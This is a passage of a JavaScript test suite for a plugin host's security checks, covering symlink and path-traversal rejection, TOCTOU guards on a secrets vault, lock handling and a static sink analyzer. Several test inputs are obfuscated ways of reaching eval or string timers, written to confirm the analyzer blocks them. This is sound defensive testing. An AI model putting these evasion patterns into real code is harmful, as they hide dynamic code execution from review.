    const asyncMiss = await loadVerifiedMainHookModuleAsync(missingEntry, mhRoot, mhManifest, null, { strictTrustPolicy: false });
    assert.equal(asyncMiss.ok, false);
    assert.equal(asyncMiss.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');

    const realHookPath = path.join(mhRoot, 'hook.js');
    const origLstatSync = fs.lstatSync;
    const origRealpathSync = fs.realpathSync;
    let rpSyncHits = 0;
    fs.realpathSync = (p, opts) => {
      if (path.basename(String(p)) === 'hook.js') {
        rpSyncHits += 1;
        if (rpSyncHits >= 2) throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
      }
      return origRealpathSync.call(fs, p, opts);
    };
    try {
      const rpMiss = loadVerifiedMainHookModule(realHookPath, mhRoot, mhManifest, null, { strictTrustPolicy: false });
      assert.equal(rpMiss.ok, false);
      assert.equal(rpMiss.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');
    } finally {
      fs.realpathSync = origRealpathSync;
    }

    const origRealpathAsync = fs.promises.realpath;
    let rpAsyncHits = 0;
    fs.promises.realpath = async (p, opts) => {
      if (path.basename(String(p)) === 'hook.js') {
        rpAsyncHits += 1;
        if (rpAsyncHits >= 2) throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
      }
      return origRealpathAsync.call(fs.promises, p, opts);
    };
    try {
      const rpMissAsync = await loadVerifiedMainHookModuleAsync(realHookPath, mhRoot, mhManifest, null, { strictTrustPolicy: false });
      assert.equal(rpMissAsync.ok, false);
      assert.equal(rpMissAsync.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');
    } finally {
      fs.promises.realpath = origRealpathAsync;
    }

    let lstatSyncHits = 0;
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'hook.js') {
        lstatSyncHits += 1;
        if (lstatSyncHits >= 4) throw new Error('EIO_STAT');
      }
      return origLstatSync.call(fs, p, opts);
    });
    try {
      const statFail = loadVerifiedMainHookModule(realHookPath, mhRoot, mhManifest, null, { strictTrustPolicy: false });
      assert.equal(statFail.ok, false);
      assert.equal(statFail.reason, 'ERR_MAIN_HOOK_ENTRY_STAT_FAILED');
    } finally {
      Reflect.set(fs, 'lstatSync', origLstatSync);
    }

    // 3. host-admin-service: lockless mode, rendererMode=none with expectedRendererBundleSha256 mismatch, and busy lock failure
    const addonsDir = path.join(tmpDir, 'addons');
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const hookOnlyPlug = path.join(pluginsRoot, 'com.ex.hookonly65');
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(hookOnlyPlug, { recursive: true });
    fs.writeFileSync(path.join(hookOnlyPlug, 'hook.js'), 'module.exports = { onLoad() {} };\n', 'utf8');
    fs.writeFileSync(
      path.join(addonsDir, 'com.ex.hookonly65.json'),
      JSON.stringify({
        schemaVersion: 4,
        pluginId: 'com.ex.hookonly65',
        displayName: 'HookOnly65',
        version: '1.0.0',
        trustLevel: 'trusted',
        capabilities: ['mainHook'],
        compatibility: { minHostVersion: '6.0.0' },
        entry: { mainHookScript: 'hook.js' },
      }),
      'utf8'
    );
    const policyPath = path.join(tmpDir, 'trust-policy.json');
    const locklessSvc = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath: policyPath,
      addonsLockPath: '',
    });
    const modeMismatch = await locklessSvc.approveAddonTrust('com.ex.hookonly65', {
      expectedRendererBundleSha256: 'a'.repeat(64),
    });
    assert.equal(modeMismatch.ok, false);
    assert.equal(modeMismatch.reason, 'ERR_TRUST_POLICY_RENDERER_MODE_MISMATCH');

    const okApprove = await locklessSvc.approveAddonTrust('com.ex.hookonly65');
    assert.equal(okApprove.ok, true);
    assert.equal(okApprove.record.rendererMode, 'none');

    // Held cross-process lock causes approveAddonTrust to fail closed with LOCK_BUSY
    const heldLockPath = path.join(tmpDir, 'addons.lock');
    const heldLock = await acquireExclusiveLockDetailedAsync(heldLockPath, 30000);
    assert.equal(heldLock.ok, true);
    try {
      const lockedSvc = createHostAdminService({
        addonsDir,
        pluginsRootDir: pluginsRoot,
        trustPolicyPath: policyPath,
        addonsLockPath: heldLockPath,
      });
      const busyApprove = await lockedSvc.approveAddonTrust('com.ex.hookonly65');
      assert.equal(busyApprove.ok, false);
      assert.equal(busyApprove.reason, LOCK_ERROR_CODES.LOCK_BUSY);
    } finally {
      await releaseExclusiveLockAsync(heldLockPath, heldLock.token);
    }

    // 4. fs-lock-atomic: post-mkdir ancestor symlink rejection, stale lock rm-failure tolerance, and unlink/rmdir cleanup fault isolation
    const postMkdirLock = path.join(tmpDir, 'sub65', 'post-mkdir.lock');
    let ancestorChecks = 0;
    const postSymFsp = {
      ...fs.promises,
      lstat: async (p, opts) => {
        const s = String(p);
        if (path.basename(s) === 'sub65') {
          ancestorChecks += 1;
          if (ancestorChecks >= 2) {
            return { isSymbolicLink: () => true, isDirectory: () => false, isFile: () => false };
          }
        }
        return fs.promises.lstat(p, opts);
      },
    };
    const postSymRes = await acquireExclusiveLockDetailedAsync(postMkdirLock, 2000, {
      retryDelaysMs: [],
      fsPromises: postSymFsp,
    });
    assert.equal(postSymRes.ok, false);
    assert.equal(postSymRes.code, LOCK_ERROR_CODES.SYMLINK_REJECTED);

    // Stale lock dir whose temp cleanup rm() throws still succeeds in reclaiming and acquiring
    const staleRmLock = path.join(tmpDir, 'stale-rm.lock');
    fs.mkdirSync(staleRmLock, { recursive: true });
    const oldTime = new Date(Date.now() - 60000);
    fs.utimesSync(staleRmLock, oldTime, oldTime);
    const staleRmFsp = {
      ...fs.promises,
      rm: async () => { throw new Error('EPERM_RM'); },
      unlink: async () => { throw new Error('EPERM_UNLINK'); },
    };
    const reclaimed = await acquireExclusiveLockDetailedAsync(staleRmLock, 2000, {
      retryDelaysMs: [],
      fsPromises: staleRmFsp,
    });
    assert.equal(reclaimed.ok, true);
    await releaseExclusiveLockAsync(staleRmLock, reclaimed.token);
    // Clean up any leftover renamed stale temp directories under tmpDir via final rmSync
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-66: snapshot/stat-vector boundary rejections and status-item-registry/context-v3 fault isolation', async () => {
  const {
    snapshotRendererBundleInMemory,
    snapshotRendererBundleInMemoryAsync,
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');
  const { createStorageV3 } = require('../../src/runtime/renderer/storage-v3');

  const tmpDir = makeTempDir('extenra-v600-66-');
  try {
    // 1. renderer-bundle-snapshot: mainHookScript escape/non-ENOENT error & stat-vector special-file/realpath-escape fail-closed
    const plugDir = path.join(tmpDir, 'plug66');
    const srcDir = path.join(plugDir, 'src');
    fs.mkdirSync(srcDir, { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = { activate() {} };\n', 'utf8');
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };

    assert.throws(
      () => snapshotRendererBundleInMemory(plugDir, spec, { mainHookScript: '../outside.js' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(plugDir, spec, { mainHookScript: '../outside.js' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );

    const origRealpathSync = fs.realpathSync;
    fs.realpathSync = (p, opts) => {
      if (path.basename(String(p)) === 'hook-eacces.js') {
        throw Object.assign(new Error('EACCES'), { code: 'EACCES' });
      }
      return origRealpathSync.call(fs, p, opts);
    };
    try {
      assert.throws(
        () => snapshotRendererBundleInMemory(plugDir, spec, { mainHookScript: 'hook-eacces.js' }),
        /ERR_BUNDLE_SYMLINK_ESCAPE/
      );
      assert.equal(computeBundleStatVector(plugDir, spec, { mainHookScript: 'hook-eacces.js' }), null);
    } finally {
      fs.realpathSync = origRealpathSync;
    }

    const origRealpathAsync = fs.promises.realpath;
    fs.promises.realpath = async (p, opts) => {
      if (path.basename(String(p)) === 'index.js') {
        return path.join(tmpDir, 'escaped-outside.js');
      }
      return origRealpathAsync.call(fs.promises, p, opts);
    };
    try {
      assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null);
    } finally {
      fs.promises.realpath = origRealpathAsync;
    }

    const origLstatSync = fs.lstatSync;
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'index.js') {
        return {
          dev: 1n,
          ino: 99n,
          nlink: 1n,
          size: 0n,
          mtimeNs: 1n,
          ctimeNs: 1n,
          isSymbolicLink: () => false,
          isDirectory: () => false,
          isFile: () => false,
        };
      }
      return origLstatSync.call(fs, p, opts);
    });
    try {
      assert.equal(computeBundleStatVector(plugDir, spec), null);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstatSync);
    }

    // 2. status-item-registry: locale getLabel/unsubLocale throw, delegated removeItem throw, and throwing onError/console.warn isolation
    const statusErrors = [];
    let localeCb = null;
    const fakeThemeI18n = {
      getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
      buildTokenCss: () => ':host{}',
      onLocaleDidChange: (cb) => {
        localeCb = cb;
        return () => { throw new Error('unsub_boom'); };
      },
    };
    const fakeServiceBus = {
      getInternalService: (id) =>
        id === 'host.statusbar'
          ? {
              impl: {
                registerItem: () => ({ delegated: true }),
                removeItem: () => { throw new Error('remove_boom'); },
              },
            }
          : null,
    };
    const reg = createStatusItemRegistry(null, null, {
      themeAndI18n: fakeThemeI18n,
      serviceBus: fakeServiceBus,
      onError: (ctx) => {
        statusErrors.push(ctx);
      },
    });
    const item = reg.registerStatusItem('com.ex.s66', {
      id: 'badge',
      label: 'Initial',
      getLabel: () => { throw new Error('label_boom'); },
    });
    assert.equal(typeof localeCb, 'function');
    localeCb();
    item.dispose();
    assert.ok(statusErrors.some((c) => c.startsWith('status_item_locale_label_failed:')));
    assert.ok(statusErrors.some((c) => c.startsWith('status_item_unsub_locale_failed:')));
    assert.ok(statusErrors.some((c) => c.startsWith('delegate_remove_failed:')));

    // Throwing onError + throwing console.warn must not escape reportStatusError
    const origWarn = console.warn;
    console.warn = () => { throw new Error('console_blocked'); };
    try {
      const regThrow = createStatusItemRegistry(null, null, {
        themeAndI18n: {
          ...fakeThemeI18n,
          onLocaleDidChange: () => { throw new Error('sub_boom'); },
        },
        serviceBus: fakeServiceBus,
        onError: () => { throw new Error('sink_boom'); },
      });
      const it2 = regThrow.registerStatusItem('com.ex.s66b', {
        id: 'b2',
        label: 'Ok',
        getLabel: () => 'Next',
      });
      it2.dispose();
    } finally {
      console.warn = origWarn;
    }

    // 3. context-v3: onVisibilityChange cleanup throw, whenDomReady cleanup/abort-cleanup throw, and canvas theme sync throw isolation
    const nonFatal = [];
    const docListeners = new Map();
    const fakeDoc = {
      readyState: 'loading',
      visibilityState: 'visible',
      documentElement: { tagName: 'HTML', nodeType: 1 },
      body: { tagName: 'BODY', nodeType: 1, appendChild() {} },
      createElement: (tag) => ({
        tagName: String(tag).toUpperCase(),
        nodeType: 1,
        style: {},
        textContent: '',
        setAttribute() {},
      }),
      addEventListener: (ev, cb) => { docListeners.set(ev, cb); },
      removeEventListener: (ev) => {
        if (ev === 'DOMContentLoaded' || ev === 'visibilitychange') throw new Error(`rm_${ev}_boom`);
      },
    };
    let themeChangeCb = null;
    const disposers = [];
    const ctxHandle = createAddonContextV3({
      pluginMeta: {
        pluginId: 'com.ex.c66',
        displayName: 'C66',
        version: '1.0.0',
        trustLevel: 'restricted',
        uiSlots: [{ slotId: 'c66-canvas', slot: 'status-bar' }],
      },
      doc: fakeDoc,
      win: {
        addEventListener() {},
        removeEventListener() {},
      },
      hostBridge: {},
      storageV3: createStorageV3(null, {}),
      assertActive: () => {},
      addDisposer: (fn) => disposers.push(fn),
      disposeSelf: () => {},
      runSafe: (fn) => fn(),
      addManagedListener: (target, ev, cb) => {
        if (target && typeof target.addEventListener === 'function') target.addEventListener(ev, cb);
        return () => {
          if (target && typeof target.removeEventListener === 'function') target.removeEventListener(ev, cb);
        };
      },
      safeTimers: {
        setTimeout: (fn, ms) => setTimeout(fn, ms),
        clearTimeout: (id) => clearTimeout(id),
        setInterval: (fn, ms) => setInterval(fn, ms),
        clearInterval: (id) => clearInterval(id),
      },
      onPluginError: (a, b) => nonFatal.push(`${a}:${b}`),
      themeAndI18n: {
        getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
        buildTokenCss: (mode) => {
          if (mode === 'boom') throw new Error('css_boom');
          return ':host{}';
        },
        createThemeHandle: () => ({
          onDidChange: (cb) => { themeChangeCb = cb; return () => {}; },
        }),
        createI18nHandle: () => ({
          t: (k) => k,
          getLocale: () => 'en',
          onDidChange: () => () => {},
        }),
      },
      slotManager: {
        mountSlot: () => ({
          shadowRoot: { firstChild: null, appendChild() {} },
          dispose() {},
        }),
      },
    });
    const origCtxWarn = console.warn;
    const hijackedLogs = [];
    console.warn = (...args) => hijackedLogs.push(args.map(String).join(' '));
    try {
      const unsubVis = ctxHandle.lifecycle.onVisibilityChange(() => {});
      unsubVis();
      const readyPromise = ctxHandle.lifecycle.whenDomReady();
      const domReadyCb = docListeners.get('DOMContentLoaded');
      assert.equal(typeof domReadyCb, 'function');
      domReadyCb();
      assert.equal(await readyPromise, true);

      ctxHandle.ui.mountCanvas('c66-canvas', {});
      assert.equal(typeof themeChangeCb, 'function');
      themeChangeCb({ mode: 'boom' });
    } finally {
      console.warn = origCtxWarn;
    }
    // Live console.warn hijacking must NOT intercept boot-captured reportSafeWarn diagnostics
    assert.equal(hijackedLogs.length, 0);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-67: js-sink-analyzer 6-sibling cap overflow, 2-class conditional, defineProperty/defineSetter, direct recursion, fixed-point widening, FP-1 zero-false-positive, and @extenra/sdk root exports', () => {
  const sdkRoot = require('../../packages/sdk/src/index');
  assert.equal(sdkRoot.TEST_HOST_SURFACE.DESKTOP, 'desktop');
  assert.equal(sdkRoot.TEST_HOST_SURFACE.REMOTE_WEB, 'remote-web');
  assert.equal(sdkRoot.TEST_HOST_ERROR.SECRETS_QUOTA_EXCEEDED, 'ERR_SECRETS_QUOTA_EXCEEDED');

  const mkGraph = (files) => {
    const map = new Map();
    for (const [k, src] of Object.entries(files)) {
      map.set(k, { buf: Buffer.from(src, 'utf8') });
    }
    return analyzeModuleGraph(map, 'index.js', { acorn });
  };

  // 1. Fixed-point widening (loop-growth-join) must fail closed when multi-round widening occurs
  const loopGrowthJoin = mkGraph({
    'helper.js': `
      const items = [];
      function pushPart(p) { items.push(p); return items.join(''); }
      module.exports = { pushPart };
    `,
    'index.js': `
      const { pushPart } = require('./helper.js');
      let s = '';
      for (let i = 0; i < 6; i += 1) {
        s = pushPart(i === 0 ? 'e' : i === 1 ? 'v' : i === 2 ? 'a' : i === 3 ? 'l' : '');
      }
      window[s]('1');
    `,
  });
  assert.equal(loopGrowthJoin.ok, false, 'multi-round fixed-point widening must fail closed on sink');

  // 2. 13-function union call, 13-class new, TaggedTemplate, Object.groupBy, await thenable (.bind & 13-fn), 9 hoisted same-name functions
  const fns13 = Array.from({ length: 13 }, (_, i) => `function f${i}(g) { ${i === 12 ? "g('1', 0);" : 'void g;'} }`).join('\n');
  const sel13 = Array.from({ length: 13 }, (_, i) => `if (c === ${i}) fn = f${i};`).join('\n');
  const capDirectCall = mkGraph({ 'index.js': `${fns13}\nlet fn = f0;\n${sel13}\nfn(setTimeout);` });
  assert.equal(capDirectCall.ok, false, '13-function union direct call must fail closed');

  const cls13 = Array.from({ length: 13 }, (_, i) => `class C${i} { constructor() { this.k = '${i === 12 ? 'eval' : `ok${i}`}'; } }`).join('\n');
  const selCls13 = Array.from({ length: 13 }, (_, i) => `if (c === ${i}) K = C${i};`).join('\n');
  const capClass13 = mkGraph({ 'index.js': `${cls13}\nlet K = C0;\n${selCls13}\nconst inst = new K();\nwindow[inst.k]('1');` });
  assert.equal(capClass13.ok, false, '13-class union new must fail closed');

  const bindThenable = mkGraph({
    'index.js': `
      function run(cb) { cb('eval'); }
      async function go() {
        const obj = { then: run.bind(null) };
        const k = await obj;
        window[k]('1');
      }
      go();
    `,
  });
  assert.equal(bindThenable.ok, false, 'await thenable with bound function must be evaluated');

  const hoisted9 = Array.from({ length: 9 }, (_, i) => `{ function h() { return '${i === 8 ? 'eval' : `s${i}`}'; } }`).join('\n');
  const capHoisted9 = mkGraph({ 'index.js': `${hoisted9}\nwindow[h()]('1');` });
  assert.equal(capHoisted9.ok, false, '9 same-name hoisted functions exceeding cap must fail closed');

  // 3. 2-class conditional Identifier path (classNodes preservation)
  const twoClassCond = mkGraph({
    'index.js': `
      class C1 { constructor() { this.k = 'safe'; } }
      class C2 { constructor() { this.k = 'eval'; } }
      let Cls = C1;
      if (c1) Cls = c2 ? C1 : C2;
      const inst = new Cls();
      window[inst.k]('1');
    `,
  });
  assert.equal(twoClassCond.ok, false, '2-class conditional must preserve classNodes');

  // 4. Object.defineProperty / __defineSetter__ set accessor propagation
  const defPropSet = mkGraph({
    'index.js': `
      const o = {};
      Object.defineProperty(o, 'run', { set(g) { g('1', 0); } });
      o.run = setTimeout;
    `,
  });
  assert.equal(defPropSet.ok, false, 'Object.defineProperty set accessor must propagate');

  const legacySetter = mkGraph({
    'index.js': `
      const o = {};
      o.__defineSetter__('run', function(g) { g('1', 0); });
      o.run = setTimeout;
    `,
  });
  assert.equal(legacySetter.ok, false, '__defineSetter__ must propagate');

  // 5. Direct recursion fail-closed
  const directRec = mkGraph({
    'index.js': `
      function build(n, acc) {
        if (n <= 0) return acc;
        return build(n - 1, acc + (n === 2 ? 'ev' : 'al'));
      }
      window[build(2, '')]('1');
    `,
  });
  assert.equal(directRec.ok, false, 'direct recursive string builder must fail closed');

  // 6. Privileged Web APIs & Symbol indirect lookup & array instance meta-call
  for (const [label, src] of [
    ['trustedTypes-dyn', 'const k = globalThis.u; trustedTypes[k];'],
    ['customElements-dyn', 'const k = globalThis.u; customElements[k];'],
    ['symbol-var-replace', "const s = Symbol.replace; const o = { [s]() { return 'eval'; } }; window['x'.replace(o, '')]('1');"],
    ['arr-inst-push-call', "const a = ['safe']; a.push.call(a, 'eval'); window[a[1]]('1');"],
  ]) {
    assert.equal(mkGraph({ 'index.js': src }).ok, false, `must block ${label}`);
  }

  // 7. Benign pure-arithmetic array tail indexing (FP-1) must NOT false-positive
  const benignTail = mkGraph({
    'index.js': `
      function lastLine(text) {
        const lines = String(text || '').split('\\n');
        const tail = lines[lines.length - 1];
        return tail ? tail.trim() : '';
      }
      module.exports = { lastLine };
    `,
  });
  assert.equal(benignTail.ok, true, `benign tail indexing must pass without false positive: ${JSON.stringify(benignTail.violations)}`);
});

test('TC-V600-68: secrets-vault symlink pre-realpath guard, snapshot mainHook junction walk, remote-bridge token-epoch & cross-instance RMW lock, and config-bridge plugin-files zero-sync async', async () => {
  const { createSecretsVault } = require('../../src/runtime/main/secrets-vault');
  const {
    snapshotRendererBundleInMemory,
    snapshotRendererBundleInMemoryAsync,
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { createRemoteBridgeServer } = require('../../src/runtime/main/remote-bridge-server');
  const { createUpdateManager } = require('../../src/runtime/main/update-manager');
  const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
  const { writeAtomicSync } = require('../../src/adapters/fs-lock-atomic');

  const tmpDir = makeTempDir('extenra-v600-68-');
  try {
    // 1. secrets-vault: dangling/live symlink rejected BEFORE realpath is ever called
    const vaultPath = path.join(tmpDir, 'vault-sym.json');
    let vaultRpCalls = 0;
    const symFs = {
      ...fs,
      lstatSync: (p, opts) => {
        if (String(p) === vaultPath) {
          return { isSymbolicLink: () => true, isFile: () => false, isDirectory: () => false, nlink: 1n };
        }
        return fs.lstatSync(p, opts);
      },
      realpathSync: (p, opts) => {
        if (String(p) === vaultPath) {
          vaultRpCalls += 1;
          const e = new Error('ENOENT');
          e.code = 'ENOENT';
          throw e;
        }
        return fs.realpathSync(p, opts);
      },
      promises: {
        ...fs.promises,
        lstat: async (p, opts) => {
          if (String(p) === vaultPath) {
            return { isSymbolicLink: () => true, isFile: () => false, isDirectory: () => false, nlink: 1n };
          }
          return fs.promises.lstat(p, opts);
        },
        realpath: async (p, opts) => {
          if (String(p) === vaultPath) {
            vaultRpCalls += 1;
            const e = new Error('ENOENT');
            e.code = 'ENOENT';
            throw e;
          }
          return fs.promises.realpath(p, opts);
        },
      },
    };
    const fakeSafeStorage = {
      isEncryptionAvailable: () => true,
      encryptString: (s) => Buffer.from(String(s), 'utf8'),
      decryptString: (b) => Buffer.from(b).toString('utf8'),
    };
    const symVault = createSecretsVault({ vaultPath, fsImpl: symFs, safeStorage: fakeSafeStorage });
    const binding = { pluginId: 'com.ex.v68', maxKeys: 32, maxBytes: 4096, allowRead: true };
    const syncSymRes = symVault.setSecret('com.ex.v68', binding, 'tok', 'sec');
    assert.equal(syncSymRes.ok, false);
    assert.equal(syncSymRes.reason, 'ERR_SECRETS_VAULT_SYMLINK_FORBIDDEN');
    const asyncSymRes = await symVault.setSecretAsync('com.ex.v68', binding, 'tok', 'sec');
    assert.equal(asyncSymRes.ok, false);
    assert.equal(asyncSymRes.reason, 'ERR_SECRETS_VAULT_SYMLINK_FORBIDDEN');
    assert.equal(vaultRpCalls, 0, 'realpath must never be invoked on symlink vault target');

    // 1b. secrets-vault TOCTOU write-path guard: read phase passes (ENOENT), then write-stage lstat observes dangling symlink BEFORE realpath
    const toctouSyncPath = path.join(tmpDir, 'vault-toctou-sync.json');
    let syncLstatHits = 0;
    let syncRpHits = 0;
    const toctouSyncFs = {
      ...fs,
      lstatSync: (p, opts) => {
        if (path.resolve(String(p)) === path.resolve(toctouSyncPath)) {
          syncLstatHits += 1;
          if (syncLstatHits === 1) {
            const e = new Error('ENOENT');
            e.code = 'ENOENT';
            throw e;
          }
          return { isSymbolicLink: () => true, isFile: () => false, isDirectory: () => false, nlink: 1n };
        }
        return fs.lstatSync(p, opts);
      },
      realpathSync: (p, opts) => {
        if (path.resolve(String(p)) === path.resolve(toctouSyncPath)) {
          syncRpHits += 1;
          const e = new Error('ENOENT');
          e.code = 'ENOENT';
          throw e;
        }
        return fs.realpathSync(p, opts);
      },
    };
    const toctouSyncVault = createSecretsVault({ vaultPath: toctouSyncPath, fsImpl: toctouSyncFs, safeStorage: fakeSafeStorage });
    const toctouSyncRes = toctouSyncVault.setSecret('com.ex.v68', binding, 'tok', 'sec');
    assert.equal(toctouSyncRes.ok, false, 'sync write stage must reject dangling symlink injected after read');
    assert.equal(toctouSyncRes.reason, 'ERR_SECRETS_VAULT_SYMLINK_FORBIDDEN');
    assert.equal(syncLstatHits, 2, 'sync test must reach prepareVaultWrite lstat stage');
    assert.equal(syncRpHits, 0, 'sync prepareVaultWrite must reject symlink before calling realpathSync');

    const toctouAsyncPath = path.join(tmpDir, 'vault-toctou-async.json');
    let asyncLstatHits = 0;
    let asyncRpHits = 0;
    const toctouAsyncFs = {
      ...fs,
      promises: {
        ...fs.promises,
        lstat: async (p, opts) => {
          if (path.resolve(String(p)) === path.resolve(toctouAsyncPath)) {
            asyncLstatHits += 1;
            if (asyncLstatHits === 1) {
              const e = new Error('ENOENT');
              e.code = 'ENOENT';
              throw e;
            }
            return { isSymbolicLink: () => true, isFile: () => false, isDirectory: () => false, nlink: 1n };
          }
          return fs.promises.lstat(p, opts);
        },
        realpath: async (p, opts) => {
          if (path.resolve(String(p)) === path.resolve(toctouAsyncPath)) {
            asyncRpHits += 1;
            const e = new Error('ENOENT');
            e.code = 'ENOENT';
            throw e;
          }
          return fs.promises.realpath(p, opts);
        },
      },
    };
    const toctouAsyncVault = createSecretsVault({ vaultPath: toctouAsyncPath, fsImpl: toctouAsyncFs, safeStorage: fakeSafeStorage });
    const toctouAsyncRes = await toctouAsyncVault.setSecretAsync('com.ex.v68', binding, 'tok', 'sec');
    assert.equal(toctouAsyncRes.ok, false, 'async write stage must reject dangling symlink injected after read');
    assert.equal(toctouAsyncRes.reason, 'ERR_SECRETS_VAULT_SYMLINK_FORBIDDEN');
    assert.equal(asyncLstatHits, 2, 'async test must reach prepareVaultWriteAsync lstat stage');
    assert.equal(asyncRpHits, 0, 'async prepareVaultWriteAsync must reject symlink before calling realpath');

    // 2. renderer-bundle-snapshot: intermediate directory junction/symlink in mainHookScript rejected in both sync & async
    const plugDir = path.join(tmpDir, 'plug68');
    const outDir = path.join(tmpDir, 'outside-hooks');
    fs.mkdirSync(path.join(plugDir, 'src'), { recursive: true });
    fs.mkdirSync(outDir, { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = {};\n', 'utf8');
    fs.writeFileSync(path.join(outDir, 'hook.js'), 'module.exports = {};\n', 'utf8');
    const juncPath = path.join(plugDir, 'hooks-link');
    fs.symlinkSync(outDir, juncPath, 'junction');
    const bSpec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    assert.throws(
      () => snapshotRendererBundleInMemory(plugDir, bSpec, { mainHookScript: 'hooks-link/hook.js' }),
      /ERR_BUNDLE_SYMLINK_ESCAPE/
    );
    await assert.rejects(
      () => snapshotRendererBundleInMemoryAsync(plugDir, bSpec, { mainHookScript: 'hooks-link/hook.js' }),
      /ERR_BUNDLE_SYMLINK_ESCAPE/
    );
    assert.equal(computeBundleStatVector(plugDir, bSpec, { mainHookScript: 'hooks-link/hook.js' }), null);
    assert.equal(await computeBundleStatVectorAsync(plugDir, bSpec, { mainHookScript: 'hooks-link/hook.js' }), null);

    // 3. remote-bridge-server: rotateToken during awaited configure() never resurrects revoked token
    const rbsCfg = path.join(tmpDir, 'rbs-race.json');
    const rbs = createRemoteBridgeServer({ configPath: rbsCfg });
    const cfgPromise = rbs.configure({ enabled: false, allowedOrigins: ['https://one.example'] });
    const rotRes = rbs.rotateToken();
    await cfgPromise;
    assert.equal(rotRes.ok, true);
    const savedRbs = JSON.parse(fs.readFileSync(rbsCfg, 'utf8'));
    assert.equal(savedRbs.token, rotRes.status.token, 'Disk config must preserve rotated token rather than stale pre-rotation token');
    await rbs.dispose();

    // 4. Cross-instance parallel writes to secrets-vault (2 instances x 12) and plugin-sources (2 instances x 8) lose 0 records
    const sharedVaultFile = path.join(tmpDir, 'shared-vault.json');
    const vA = createSecretsVault({ vaultPath: sharedVaultFile, safeStorage: fakeSafeStorage });
    const vB = createSecretsVault({ vaultPath: sharedVaultFile, safeStorage: fakeSafeStorage });
    const vJobs = [
      ...Array.from({ length: 12 }, (_, i) => vA.setSecretAsync('com.ex.v68', binding, `a_${i}`, `va_${i}`)),
      ...Array.from({ length: 12 }, (_, i) => vB.setSecretAsync('com.ex.v68', binding, `b_${i}`, `vb_${i}`)),
    ];
    const vAll = await Promise.all(vJobs);
    assert.equal(vAll.every((r) => r.ok === true), true);
    assert.equal((await vA.listSecretKeysAsync('com.ex.v68', binding)).keys.length, 24);

    const addonsDir = path.join(tmpDir, 'addons68');
    const pluginsRoot = path.join(tmpDir, 'plugins68');
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(pluginsRoot, { recursive: true });
    const uA = createUpdateManager({ hostDataDir: tmpDir, addonsDir, pluginsRootDir: pluginsRoot, disableScheduler: true });
    const uB = createUpdateManager({ hostDataDir: tmpDir, addonsDir, pluginsRootDir: pluginsRoot, disableScheduler: true });
    const uJobs = [
      ...Array.from({ length: 8 }, (_, i) => uA.recordPluginSourceAsync(`com.ex.ua${i}`, { source: { owner: 'trusted-owner', repo: `ua-${i}` } })),
      ...Array.from({ length: 8 }, (_, i) => uB.recordPluginSourceAsync(`com.ex.ub${i}`, { source: { owner: 'trusted-owner', repo: `ub-${i}` } })),
    ];
    const uAll = await Promise.all(uJobs);
    assert.equal(uAll.every((r) => r.ok === true), true);
    const psDisk = JSON.parse(fs.readFileSync(path.join(tmpDir, 'plugin-sources.json'), 'utf8'));
    assert.equal(Object.keys(psDisk.plugins).length, 16);
    await uA.dispose();
    await uB.dispose();

    // 5. config-bridge readScopeForPluginAsync('plugin-files') performs 0 sync FS calls & writeAtomicSync rejects hardlinked targets
    const pfDir = path.join(tmpDir, 'pf-scope');
    fs.mkdirSync(path.join(pfDir, 'com.ex.pf68'), { recursive: true });
    fs.writeFileSync(path.join(pfDir, 'com.ex.pf68', 'settings.json'), '{"hello":1}\n', 'utf8');
    let syncFsHits = 0;
    const trackedFs = {
      ...fs,
      lstatSync: (...a) => { syncFsHits += 1; return fs.lstatSync(...a); },
      readdirSync: (...a) => { syncFsHits += 1; return fs.readdirSync(...a); },
      openSync: (...a) => { syncFsHits += 1; return fs.openSync(...a); },
      readFileSync: (...a) => { syncFsHits += 1; return fs.readFileSync(...a); },
      promises: { ...fs.promises },
    };
    const cb68 = createConfigBridge({
      configScopes: { 'demo:pf': { kind: 'plugin-files', rootDir: pfDir, fileName: 'settings.json', access: 'ro', maxBytes: 4096 } },
      fsImpl: trackedFs,
    });
    const pfRes = await cb68.readScopeForPluginAsync('com.ex.pf68', { pluginId: 'com.ex.pf68', scopes: [{ scopeId: 'demo:pf', access: 'ro', maxBytes: 4096 }] }, 'demo:pf');
    assert.equal(pfRes.ok, true);
    assert.equal(syncFsHits, 0, 'readScopeForPluginAsync(plugin-files) must perform 0 sync FS calls');

    const hlOrig = path.join(tmpDir, 'atomic-orig.txt');
    const hlTarget = path.join(tmpDir, 'atomic-hl.txt');
    fs.writeFileSync(hlOrig, 'KEEP', 'utf8');
    fs.linkSync(hlOrig, hlTarget);
